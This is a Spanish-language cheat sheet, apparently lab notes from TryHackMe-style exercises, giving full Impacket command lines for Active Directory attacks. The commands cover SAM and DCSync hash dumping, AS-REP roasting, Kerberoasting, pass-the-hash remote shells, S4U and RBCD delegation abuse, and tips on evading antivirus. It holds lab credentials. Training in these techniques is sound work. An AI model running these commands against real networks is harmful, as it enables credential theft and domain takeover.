# Impacket — SMB, hashes y ejecución remota

Comandos de Impacket: conexión SMB, volcado de hashes, ataques Kerberos y shell remota.

Índice de subsecciones:

- §3 · Volcar el SAM y el SYSTEM (hashes locales) — `impacket-secretsdump` (local, remoto y DCSync)
- §5 · Conexión SMB con Impacket — `impacket-smbclient`
- §6 · SMB con Impacket (THM) — `impacket-smbclient`
- §7 · AS-REP Roasting — `impacket-GetNPUsers`
- §10 · Acceso como administrador — ejecutores `psexec`, `wmiexec`, `smbexec`, `dcomexec`, `atexec`
- §15 · Delegación restringida con transición de protocolo (S4U) — `findDelegation`, `getST`
- §16 · Kerberoasting — `impacket-GetUserSPNs`
- §17 · RBCD — delegación basada en recursos — `impacket-addcomputer`, `impacket-rbcd`

## 3. Volcar el SAM y el SYSTEM (hashes locales)

Alternativa sin mimikatz, desde Kali con los ficheros ya descargados:

```
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

Volcado remoto sin necesidad de shell en la máquina (vía SMB, con credenciales de admin):

```
impacket-secretsdump 'WRK/Administrator:N3w34829DJdd?1@10.220.10.20' -outputfile local_dump
```

- `impacket-secretsdump` → extrae los hashes directamente desde Kali: volcado local (`SAM`/`SYSTEM`), y si es un dominio también NTDS (usuarios del AD) y la caché LSA.
- Formato del objetivo: `[dominio/]usuario[:contraseña]@IP`. Aquí `WRK` es el workgroup (equipo sin dominio), `Administrator` el usuario y `10.220.10.20` la IP.
- `-outputfile local_dump` → guarda todo con ese prefijo en varios ficheros: `local_dump.sam` (hashes locales), `local_dump.ntds` (si hay dominio), `local_dump.system`, `local_dump.cachedcredentials`... Evita tener que copiar la salida de la terminal.
- Requiere credenciales de administrador en el objetivo. También admite hash en vez de contraseña: `-hashes :<hashNT>`, o Kerberos: `-k -no-pass` con un ticket en `KRB5CCNAME`.
- Salida: `dominio\usuario:rid:lmhash:nthash:::` — el hash NT sirve directamente para Pass-the-Hash.

Solo los hashes del dominio, por DCSync (sin tocar el SAM local ni copiar ficheros):

```
impacket-secretsdump TRYHACKME/drgonzo:lasvegas1@10.220.10.10 -just-dc -output dc_dump
```

- `-just-dc` → ejecuta un **DCSync**: le pide al controlador de dominio que replique las credenciales (como haría un DC nuevo), en vez de leer ficheros del disco. Ideal desde una shell con credenciales de dominio pero sin permisos de SYSTEM en el DC.
- `TRYHACKME/drgonzo:lasvegas1@10.220.10.10` → dominio, usuario y contraseña del DC (`10.220.10.10`).
- `-output dc_dump` → guarda el resultado en `dc_dump.ntds`.
- Resultado: hash NT de **todos** los usuarios del dominio, incluido el KRBTGT (con él se forjan tickets Golden) y los administradores de dominio.

## 5. Conexión SMB con Impacket

```
impacket-smbclient <dominio>/<usuario>:'<contraseña>'@<IP>
```

## 6. SMB con Impacket

Conexión a un recurso SMB de otro host con credenciales:

```
impacket-smbclient thm.loc/claire:'Password123!'@192.168.11.51
```

## 7. AS-REP Roasting (usuarios sin preautenticación)

```
impacket-GetNPUsers <dominio>.thl/ -no-pass -usersfile user.txt -dc-ip <IP>
```

- Si sale `[-] User X doesn't have UF_DONT_REQUIRE_PREAUTH set` → ese usuario no sirve (todos requieren preautenticación) y el ataque queda descartado.
- Si sale un `$krb5asrep$...` → copiarlo a `hash.txt` y crackearlo con john/hashcat.

## 10. Acceso como administrador

Con Pass-the-Hash (hash NT del volcado de SAM o DCSync):

```
impacket-psexec 'TRYHACKME/Administrator@10.220.10.10' -hashes :d71ee9fb6a3f54496bdc6c941f7a2903
```

### Shell remota con Impacket

Los cinco binarios de ejecución remota de Impacket comparten la misma forma de uso. En las instalaciones actuales se invocan como `impacket-<nombre>`; en las antiguas como `<nombre>.py`:

```
impacket-psexec   '<dominio>/<usuario>@<IP>'
impacket-wmiexec  '<dominio>/<usuario>@<IP>'
impacket-smbexec  '<dominio>/<usuario>@<IP>'
impacket-dcomexec '<dominio>/<usuario>@<IP>'
impacket-atexec   '<dominio>/<usuario>@<IP>'
```

- `impacket-psexec` → sube un servicio temporal (`PSEXESVC.exe`) en el objetivo y lanza la shell. La clásica; devuelve sesión **SYSTEM**, pero es la más detectada por el antivirus.
- `impacket-wmiexec` → ejecuta vía WMI: no instala nada en disco y deja menos rastro, pero corre **como el usuario** (no SYSTEM). Buen primer intento.
- `impacket-smbexec` → vía servicios + named pipes por SMB; no depende de WMI y da sesión **SYSTEM**. Muy fiable pero ruidosa (crea y borra servicios).
- `impacket-dcomexec` → como `wmiexec` pero usando DCOM (MMC20/ShellWindows): alternativa cuando WMI está filtrado o monitorizado.
- `impacket-atexec` → lanza el comando con el Planificador de tareas (`schtasks`) y borra la tarea después; ejecuta **como el usuario**, salida por fichero temporal.

Flags comunes a los cinco:

- `-hashes :<hashNT>` → Pass-the-Hash con el hash NTLM en vez de contraseña.
- `-k -no-pass` → autenticación Kerberos con el ticket del `KRB5CCNAME` (y `-dc-ip <IP_DC>` si el DNS no resuelve).
- `-share C$` / `-target-ip <IP>` → compartir o forzar la IP cuando hay varias interfaces.
- `shell` dentro de la sesión → consola interactiva; `Ctrl+C` o `exit` para salir.

## 15. Delegación restringida con transición de protocolo (S4U)

Abuso para cuando una cuenta tiene delegación restringida con *protocol transition* (se ve con `findDelegation`): permite pedir un ticket **como otro usuario** (incluso Administrator) sin conocer su contraseña.

**1 · Ver la delegación:**

```
impacket-findDelegation <DOMINIO>/<usuario>:'<contraseña>' -dc-ip <IP_DC>
```

- En PROXY: `svc.scanner` → `Constrained w/ Protocol Transition` hacia `cifs/DC01`.

**2 · `/etc/hosts` obligatorio** (si falta, `getST` falla con `KDC_ERR_S_PRINCIPAL_UNKNOWN`):

```
<IP_DC> <DC>.<dominio> <dominio> <DC>
```

**3 · Pedir el ticket (S4U2Self + S4U2Proxy):**

```
impacket-getST -spn cifs/<DC>.<dominio> -impersonate Administrator -dc-ip <IP_DC> <DOMINIO>/<usuario>:'<contraseña>'
```

Guarda un `.ccache` con el nombre del usuario impersonado + SPN.

**4 · Usar el ticket:**

```
export KRB5CCNAME=./<nombre_del_fichero>.ccache
impacket-smbexec -k -no-pass <DOMINIO>/Administrator@<DC>.<dominio>
```

- Si da errores raros (`No such file or directory`, `Name or service not known`): `unset KRB5CCNAME` y vuelve al paso 3 exportando el nombre **exacto** del fichero (`ls` para verlo).

**Variantes en la AttackBox** (sin prefijo `impacket-`, con `.py`):

```
findDelegation.py <DOMINIO>/<usuario>:'<contraseña>' -dc-ip <IP_DC>
getST.py -spn cifs/<DC>.<dominio> -impersonate Administrator -dc-ip <IP_DC> <DOMINIO>/<usuario>:'<contraseña>'
export KRB5CCNAME=./<nombre_del_fichero>.ccache
smbexec.py -k -no-pass <DOMINIO>/Administrator@<DC>.<dominio>
```

## 16. Kerberoasting (GetUserSPNs)

Enumerar los Service Principal Names del dominio y pedir tickets de servicio para crackearlos offline:

```
impacket-GetUserSPNs <DOMINIO>/<usuario>:'<contraseña>' --request -dc-ip <IP_DC>
```

- Requiere credenciales válidas de **cualquier** usuario del dominio.
- Los SPN suelen ser cuentas de servicio (`svc.*`) con contraseñas antiguas (en Forward: SPN `helpdesk/DC01` → cuenta `svc.helpdesk`).
- `--request` devuelve además el hash `$krb5tgs$23$...` para crackear con `hashcat -m 13100` (RC4) o `-m 19700` (AES), o `john --format=krb5tgs` (ver `Hashcat.md` y `John the Ripper.md`).

## 17. RBCD — delegación basada en recursos (impacket)

Abuso cuando BloodHound marca **AddAllowedToAct** de un usuario sobre una máquina (en Forward: `r.williams` → `DC01$`):

**1 · Crear una cuenta de equipo propia** (hace falta un usuario con permiso para añadir máquinas, p. ej. una cuenta de servicio o `t.jones`):

```
impacket-addcomputer <DOMINIO>/<usuario>:'<contraseña>' -dc-host <DC>.<dominio> -dc-ip <IP_DC>
```

- Crea una cuenta de equipo (`XXXX$`) y devuelve su contraseña.

**2 · Autorizar esa cuenta a hacerse pasar por otros en la máquina destino** (desde el usuario que tiene AddAllowedToAct):

```
impacket-rbcd <DOMINIO>/<usuario>:'<contraseña>' -dc-ip <IP_DC> -dc-host <DC>.<dominio> -delegate-to "MAQUINA$" -delegate-from "CUENTA_EQUIPO$" -action write
```

- `Delegation rights modified successfully!` → la cuenta de equipo ya puede impersonar a cualquier usuario vía S4U2Proxy.

**3 · Pedir el ticket y usarlo** (mismos pasos 3-4 de la sección 15):

```
impacket-getST -spn 'cifs/<DC>.<dominio>' -impersonate 'Administrator' <DOMINIO>/CUENTA_EQUIPO$:'<contraseña_de_la_cuenta>' -dc-ip <IP_DC>
export KRB5CCNAME=Administrator@cifs_<DC>.<dominio>@<DOMINIO>.ccache
impacket-smbexec -k -no-pass <DOMINIO>/Administrator@<DC>.<dominio>
```

> Ejemplo real (Forward): `impacket-addcomputer` con `t.jones` → cuenta `DESKTOP-...$`; `impacket-rbcd` con `r.williams` → delegación sobre `DC01$`; `getST` + `smbexec -k` → shell como SYSTEM → flag.
